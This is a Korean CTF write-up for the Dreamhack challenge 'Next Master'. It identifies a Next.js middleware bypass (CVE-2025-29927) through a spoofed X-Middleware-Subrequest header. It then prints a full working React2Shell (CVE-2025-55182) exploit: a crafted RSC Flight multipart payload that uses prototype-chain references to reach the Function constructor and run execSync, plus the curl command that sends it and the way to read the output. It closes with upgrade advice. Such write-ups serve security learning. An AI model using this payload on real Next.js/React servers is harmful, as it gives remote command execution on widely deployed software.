# Next Master

[문제 링크](https://dreamhack.io/wargame/challenges/1893)

## 문제 분석

이 문제는 Next.js `15.2.2`와 React `19.0.0` 기반으로 구성된 웹 애플리케이션에서 프레임워크 버전에 내재된 공개 취약점(CVE)을 식별하고, 원격 코드 실행(RCE)을 통해 플래그(`/readflag`)를 획득하는 구조입니다.

제공된 `package.json`과 `middleware.ts`의 주요 코드는 다음과 같습니다.

```json
{
  "name": "next-master",
  "version": "0.1.0",
  "private": true,
  "scripts": {
    "migrate": "prisma migrate deploy && prisma db seed",
    "dev": "next dev --turbopack",
    "build": "next build",
    "start": "next start",
    "lint": "next lint"
  },
  "dependencies": {
    "@prisma/client": "^6.5.0",
    "jose": "^5.9.6",
    "next": "^15.2.2",
    "otpauth": "^9.3.6",
    "qrcode": "^1.5.4",
    "react": "^19.0.0",
    "react-dom": "^19.0.0",
    "validator": "^13.12.0"
  }
}
```

```typescript
import { NextRequest, NextResponse } from 'next/server'
import { decrypt } from './lib/session'
import { cookies } from 'next/headers'

export const config = {
  matcher: ['/dashboard'],
}

export async function middleware(req: NextRequest) {
  const token = (await cookies()).get('token')
  if (!token) {
    return NextResponse.redirect(
      new URL('/auth/login?msg=Please login first', req.url),
    )
  }

  const payload = await decrypt(token.value)
  if (!payload) {
    ;(await cookies()).delete('token')
    return NextResponse.redirect(
      new URL('/auth/login?msg=Invalid token', req.url),
    )
  }

  if (payload.role === 'admin') {
    return NextResponse.next()
  } else {
    return NextResponse.redirect(new URL('/auth/login?msg=Only admin', req.url))
  }
}
```

`package.json`의 의존성 버전을 확인하면 `next`가 `^15.2.2`, `react`와 `react-dom`이 `^19.0.0`으로 설정되어 있습니다. `middleware.ts`에서는 `matcher: ['/dashboard']` 설정을 통해 `/dashboard` 경로로 들어오는 요청에 한해 세션 쿠키(`token`) 복호화 및 `role === 'admin'` 권한 검증을 수행합니다.

---

## 취약점 분석

### 1. 미들웨어 우회 가능 여부 (`CVE-2025-29927`)

`next` 버전이 `15.2.2`(`15.2.3` 미만)이므로 `X-Middleware-Subrequest` 헤더 스푸핑을 이용한 미들웨어 우회 취약점(`CVE-2025-29927`)의 대상에 해당합니다.

```http
X-Middleware-Subrequest: middleware:middleware:middleware:middleware:middleware
```

위 헤더를 포함해 요청을 보내면 인증 토큰 없이 `/dashboard` 경로로 진입할 수 있습니다. 그러나 `middleware.ts`의 보호 범위가 `/dashboard` 경로로 한정되어 있고, 대시보드 페이지 진입만으로는 서버 파일 시스템의 `/readflag` 바이너리를 실행할 수 있는 경로가 열리지 않으므로 플래그를 얻기 위해서는 다른 접근이 필요합니다.

### 2. React Server Components 역직렬화 RCE (`CVE-2025-55182` / React2Shell)

`package.json`에 명시된 `react`와 `react-dom`의 버전이 `^19.0.0`이고 Next.js 15 App Router 환경으로 구동되므로, React Server Components(RSC)의 Flight 프로토콜 역직렬화 취약점인 **React2Shell(`CVE-2025-55182`)**이 적용됩니다.

클라이언트가 임의의 `Next-Action` 헤더와 `multipart/form-data` 본문을 전송하면 서버는 애플리케이션 인증 검사 이전에 `decodeReply()`를 호출하여 청크를 역직렬화합니다. 이때 `getOutlinedModel()`의 프로토타입 체인 검증 누락(`$1:__proto__:then`, `$1:constructor:constructor`)을 악용하면 `Function` 생성자를 호출해 서버 프로세스 권한으로 `/readflag`를 실행할 수 있습니다.

---

## 익스플로잇

### 1. 페이로드 작성 및 전송

`payload.json`(0번 청크)에 가짜 `Chunk` 상태와 `/readflag` 실행 후 결과를 `NEXT_REDIRECT` 예외에 담아 반환하는 코드를 작성하고, `payload2.txt`(1번 청크)가 `$@0`으로 0번 청크를 참조하도록 구성해 전송합니다.

```bash
# 1. 가짜 Chunk 구조와 /readflag 실행 코드가 포함된 0번 청크 생성
cat > payload.json <<'EOF'
{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "reason": -1,
  "value": "{\"then\":\"$B0\"}",
  "_response": {
    "_prefix": "var res=process.mainModule.require('child_process').execSync('/readflag').toString().trim();throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/login?a=${encodeURIComponent(res)};307;`});",
    "_formData": {
      "get": "$1:constructor:constructor"
    }
  }
}
EOF

# 2. 0번 청크를 Raw Chunk 객체로 참조하는 1번 청크 생성
printf '"%s"' '$@0' > payload2.txt

# 3. 임의의 Next-Action 헤더와 함께 POST 요청 전송
curl -i -sS --max-time 5 \
  -X POST '[URL]' \
  -H 'Next-Action: dontcare' \
  -F '0=<payload.json' \
  -F '1=<payload2.txt'
```

### 2. 응답 헤더에서 플래그 확인

요청이 성공하면 서버에서 `NEXT_REDIRECT` 예외가 처리되면서 응답의 `x-action-redirect` 헤더(예: `x-action-redirect: /login?a=DH%7B...%7D;push`)에 `/readflag` 실행 결과가 URL 인코딩되어 반환됩니다. 해당 쿼리 파라미터 값을 디코딩하여 플래그를 획득합니다.

---

## 결론

이 문제는 최신 프레임워크 버전을 사용할 때 `package.json`에 고정된 버전 범위에서 발생하는 공개 취약점을 판별하고, 단순 접근 제어 우회(`CVE-2025-29927`)와 원격 코드 실행(`CVE-2025-55182`)의 파급력 차이를 구분해 적절한 공격 경로를 선택하는 과정을 다룹니다.

이를 방지하기 위해서는 `next` 패키지를 `15.2.6` 이상(최신 보안 패치 포함 버전), `react` 및 `react-dom`을 `19.0.1` 이상으로 업그레이드하여 미들웨어 우회와 RSC Flight 역직렬화 취약점을 함께 해소해야 합니다.

`CVE-2025-29927`과 `CVE-2025-55182`의 상세한 동작 원리는 아래 게시글에서 확인할 수 있습니다.

* [Next.js 미들웨어 우회 취약점(CVE-2025-29927) 분석](?post=%5B20261202%5D_%5BNext.js%20%EB%AF%B8%EB%93%A4%EC%9B%A8%EC%96%B4%20%EC%9A%B0%ED%9A%8C%20%EC%B7%A8%EC%95%BD%EC%A0%90%28CVE-2025-29927%29%20%EB%B6%84%EC%84%9D%5D_%5BCVE%5D_%5B%5D_%5BX-Middleware-Subrequest%20%ED%97%A4%EB%8D%94%EC%99%80%20MAX_RECURSION_DEPTH%EB%A5%BC%20%EC%9D%B4%EC%9A%A9%ED%95%9C%20%EC%9D%B8%EA%B0%80%20%EC%9A%B0%ED%9A%8C%20%EC%9B%90%EB%A6%AC%20%EB%B6%84%EC%84%9D%5D.md)
* [React2Shell(CVE-2025-55182) RSC Flight 프로토콜 역직렬화 취약점 분석](?post=%5B20261202%5D_%5BReact2Shell%28CVE-2025-55182%29%20RSC%20Flight%20%ED%94%84%EB%A1%9C%ED%86%A0%EC%BD%9C%20%EC%97%AD%EC%A7%81%EB%A0%AC%ED%99%94%20%EC%B7%A8%EC%95%BD%EC%A0%90%20%EB%B6%84%EC%84%9D%5D_%5BCVE%5D_%5B%5D_%5BFlight%20%ED%94%84%EB%A1%9C%ED%86%A0%EC%BD%9C%EC%9D%98%20%ED%94%84%EB%A1%9C%ED%86%A0%ED%83%80%EC%9E%85%20%ED%83%90%EC%83%89%EA%B3%BC%20RCE%20%EA%B3%B5%EA%B2%A9%20%EC%B2%B4%EC%9D%B8%20%EB%B6%84%EC%84%9D%5D.md)
